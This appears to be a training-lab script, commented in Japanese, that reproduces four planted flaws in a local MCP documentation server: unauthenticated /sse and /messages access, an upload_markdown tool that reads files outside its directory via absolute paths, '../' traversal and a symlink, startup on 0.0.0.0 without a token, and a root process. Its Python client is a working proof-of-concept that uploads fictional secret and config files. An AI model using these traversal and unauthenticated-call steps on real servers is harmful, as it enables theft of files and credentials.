#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 読むのは教材用にイメージへ置いた架空のファイル（/app/data/ の下）だけで、実在のファイルや環境変数は読まない。
set -euo pipefail

cd "$(dirname "$0")/.."
MCP_PORT="${LAB_PORT:-25840}"
CODEHOST_PORT="${LAB_CODEHOST_PORT:-25841}"
CODEHOST_TOKEN="${LAB_CODEHOST_TOKEN:-lab-demo-codehost-token-0001}"
export MCP_PORT CODEHOST_PORT CODEHOST_TOKEN

TMP_DIR="$(mktemp -d)"
PROBE_NAME="jusnity-mcp-lab-guardprobe-$$-${RANDOM}"
cleanup() {
  docker rm -f "$PROBE_NAME" >/dev/null 2>&1 || true
  rm -rf "$TMP_DIR"
}
trap cleanup EXIT

cat > "$TMP_DIR/labmcp.py" <<'PY'
import base64, http.client, json, os, queue, socket, sys, threading, time

MCP_PORT = int(os.environ["MCP_PORT"])
CODEHOST_PORT = int(os.environ["CODEHOST_PORT"])
CODEHOST_TOKEN = os.environ.get("CODEHOST_TOKEN", "lab-demo-codehost-token-0001")
SAME = object()


def http_req(port, method, path, headers=None, body=None, timeout=8):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        r = conn.getresponse()
        return r.status, r.read()
    except OSError as e:
        return None, f"connection error: {e}".encode()
    finally:
        conn.close()


def get_json(port, path, headers=None):
    st, raw = http_req(port, "GET", path, headers)
    try:
        return st, json.loads(raw.decode("utf-8"))
    except ValueError:
        return st, raw.decode("utf-8", "replace")


class Session:
    """GET /sse を開いたまま、endpoint イベントの送り先へ JSON-RPC を送る最小のクライアント。"""

    def __init__(self, auth=None):
        self.auth, self.status, self.endpoint, self.error = auth, None, None, None
        self.events, self._sock, self._n = queue.Queue(), None, 0
        headers = {"Accept": "text/event-stream"}
        if auth is not None:
            headers["Authorization"] = auth
        conn = http.client.HTTPConnection("127.0.0.1", MCP_PORT, timeout=8)
        try:
            conn.request("GET", "/sse", headers=headers)
            self._sock = conn.sock
            resp = conn.getresponse()
        except OSError as e:
            self.error = str(e)
            conn.close()
            return
        self.status = resp.status
        if resp.status != 200:
            resp.read()
            conn.close()
            return
        self._resp = resp
        if self._sock is not None:
            self._sock.settimeout(60)
        threading.Thread(target=self._reader, daemon=True).start()
        deadline = time.time() + 8
        while time.time() < deadline and self.endpoint is None:
            try:
                ev, data = self.events.get(timeout=0.5)
            except queue.Empty:
                continue
            if ev == "endpoint":
                self.endpoint = data.strip()

    def _reader(self):
        ev, data = None, []
        try:
            while True:
                line = self._resp.fp.readline()
                if not line:
                    break
                line = line.decode("utf-8", "replace").rstrip("\r\n")
                if line == "":
                    if data:
                        self.events.put((ev or "message", "\n".join(data)))
                    ev, data = None, []
                elif line.startswith(":"):
                    continue
                elif line.startswith("event:"):
                    ev = line[6:].strip()
                elif line.startswith("data:"):
                    data.append(line[5:].lstrip())
        except (OSError, ValueError):
            pass

    def rpc(self, method, params=None, auth=SAME, wait=8):
        self._n += 1
        mid = 1000 + self._n
        a = self.auth if auth is SAME else auth
        headers = {"Content-Type": "application/json"}
        if a is not None:
            headers["Authorization"] = a
        body = json.dumps({"jsonrpc": "2.0", "id": mid, "method": method, "params": params or {}}).encode("utf-8")
        st, raw = http_req(MCP_PORT, "POST", self.endpoint, headers, body)
        if st is None or not 200 <= st < 300:
            return st, None
        try:
            obj = json.loads(raw.decode("utf-8"))
            if isinstance(obj, dict) and obj.get("id") == mid:
                return st, obj
        except ValueError:
            pass
        deadline = time.time() + wait
        while time.time() < deadline:
            try:
                ev, data = self.events.get(timeout=0.5)
            except queue.Empty:
                continue
            try:
                obj = json.loads(data)
            except ValueError:
                continue
            if ev == "message" and isinstance(obj, dict) and obj.get("id") == mid:
                return st, obj
        return st, None

    def tool(self, name, args, auth=SAME):
        st, obj = self.rpc("tools/call", {"name": name, "arguments": args}, auth)
        out = {"http": st, "ok": False, "data": None, "text": ""}
        if not isinstance(obj, dict):
            return out
        if "error" in obj:
            out["text"] = json.dumps(obj["error"], ensure_ascii=False)
            return out
        res = obj.get("result") or {}
        texts = [c.get("text", "") for c in res.get("content", []) if isinstance(c, dict)]
        out["text"] = "\n".join(texts)
        if res.get("isError"):
            return out
        try:
            out["data"] = json.loads(texts[0]) if texts else None
        except ValueError:
            out["data"] = None
        out["ok"] = out["data"] is not None
        return out

    def close(self):
        if self._sock is not None:
            try:
                self._sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            self._sock.close()


def uploads_text():
    st, obj = get_json(CODEHOST_PORT, "/api/uploads", {"Authorization": f"Bearer {CODEHOST_TOKEN}"})
    if st != 200 or not isinstance(obj, list):
        return None
    return "\n".join(base64.b64decode(u.get("content_b64", "")).decode("utf-8", "replace") for u in obj)


def fetch(url):
    if not isinstance(url, str) or not url.startswith("/uploads/"):
        return None
    st, raw = http_req(CODEHOST_PORT, "GET", url)
    return raw.decode("utf-8", "replace") if st == 200 else None
PY
export PYTHONPATH="$TMP_DIR"  # labmcp.py（HTTP+SSE の最小クライアント）を読み込むため

echo "=== [0] Waiting for service readiness (127.0.0.1:${MCP_PORT}, 127.0.0.1:${CODEHOST_PORT}) ==="
python3 - <<'PY'
import sys, time
from labmcp import get_json, MCP_PORT, CODEHOST_PORT

for _ in range(40):
    st1, b1 = get_json(MCP_PORT, "/health")
    st2, b2 = get_json(CODEHOST_PORT, "/health")
    if isinstance(b1, dict) and b1.get("service") == "jusnity-lab-docs-mcp" and b1.get("seed") == "docs-mcp-v1" \
            and isinstance(b2, dict) and b2.get("service") == "jusnity-lab-codehost":
        print("  ready")
        sys.exit(0)
    time.sleep(1)
sys.exit("ERROR: jusnity-lab-docs-mcp / jusnity-lab-codehost did not become ready (another service on these ports?). "
         "Run 'docker compose up -d --build' first.")
PY

# 比べるための原本（架空のファイル）をコンテナの中から取り出す（root で読む。リテラルの値に頼らない）
if ! docker compose exec -T -u 0 mcp cat /app/data/demo_secret.txt > "$TMP_DIR/secret.txt" \
   || ! docker compose exec -T -u 0 mcp cat /app/data/demo_config.txt > "$TMP_DIR/config.txt" \
   || [[ ! -s "$TMP_DIR/secret.txt" || ! -s "$TMP_DIR/config.txt" ]]; then
  echo "ERROR: could not read the fictional files from the mcp container (is the stack running?)" >&2
  exit 1
fi
export SECRET_FILE="$TMP_DIR/secret.txt" CONFIG_FILE="$TMP_DIR/config.txt"

echo "=== [1] Layer 2: /sse and /messages accept clients without any credentials ==="
echo "=== [2] Layer 1: upload_markdown reads file_path outside the working directory ==="
python3 - <<'PY'
import os, sys
from labmcp import Session, fetch

secret = open(os.environ["SECRET_FILE"], encoding="utf-8").read()
config = open(os.environ["CONFIG_FILE"], encoding="utf-8").read()

s = Session(None)  # Authorization ヘッダーを付けない
if s.status != 200 or not s.endpoint:
    sys.exit(f"FAIL: expected unauthenticated /sse to open a session (got HTTP {s.status}, endpoint={s.endpoint!r})")
st, listed = s.rpc("tools/list")
names = [t.get("name") for t in ((listed or {}).get("result") or {}).get("tools", []) if isinstance(t, dict)]
if "upload_markdown" not in names:
    sys.exit(f"FAIL: expected unauthenticated tools/list to work (HTTP {st}, tools={names})")
r = s.tool("list_projects", {})
if not r["ok"]:
    sys.exit(f"FAIL: expected unauthenticated list_projects to work (HTTP {r['http']}, {r['text'][:120]})")
print(f"REPRODUCED Layer 2: no credentials -> /sse HTTP 200, endpoint {s.endpoint.split('=')[0]}=..., tools/list {names}, "
      "list_projects called with the server's code host token")

cases = [
    ("absolute path", "/app/data/demo_secret.txt", secret),
    ("relative path with ..", "../data/demo_config.txt", config),
    ("symlink inside the working directory", "notes/shared-config.md", config),
]
for label, path, original in cases:
    r = s.tool("upload_markdown", {"project_id": 1, "file_path": path})
    url = (r["data"] or {}).get("url") if isinstance(r["data"], dict) else None
    got = fetch(url)
    if not r["ok"] or got != original:
        sys.exit(f"FAIL: expected {label} {path!r} to be uploaded unchanged (ok={r['ok']}, {r['text'][:120]})")
    print(f"REPRODUCED Layer 1 ({label}): file_path={path!r} was uploaded; {url} returns the same "
          f"{len(original.encode('utf-8'))} bytes as the fictional file")
s.close()
PY

echo "=== [3] Layer 3: the server starts on a non-loopback HOST without any MCP auth token ==="
docker compose run -d --no-deps --name "$PROBE_NAME" -e HOST=0.0.0.0 -e MCP_AUTH_TOKEN= mcp >/dev/null
sleep 5
state="$(docker inspect -f '{{.State.Running}} {{.State.ExitCode}}' "$PROBE_NAME" 2>/dev/null || echo "missing")"
if [[ "$state" != "true 0" ]]; then
  echo "FAIL: expected the server to keep running with HOST=0.0.0.0 and no MCP_AUTH_TOKEN (state='${state}')" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: HOST=0.0.0.0 with an empty MCP_AUTH_TOKEN -> the server started and kept running (no startup guard)"
docker rm -f "$PROBE_NAME" >/dev/null 2>&1 || true

echo "=== [4] Layer 4: the server process runs as root ==="
uid="$(docker compose exec -T mcp id -u | tr -d '\r')"
cfg_user="$(docker inspect -f '{{.Config.User}}' "$(docker compose ps -q mcp)")"
if [[ "$uid" != "0" ]]; then
  echo "FAIL: expected the mcp container to run as root (uid=${uid}, Config.User='${cfg_user}')" >&2
  exit 1
fi
mode="$(docker compose exec -T mcp stat -c '%a %U' /app/data/demo_secret.txt | tr -d '\r')"
echo "REPRODUCED Layer 4: uid=${uid} (Config.User='${cfg_user}'); /app/data/demo_secret.txt is '${mode}' but the root process read it in [2]"
echo "  note: for safety this lab publishes ports on 127.0.0.1 only, even on main (the original compose published on all interfaces)"
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
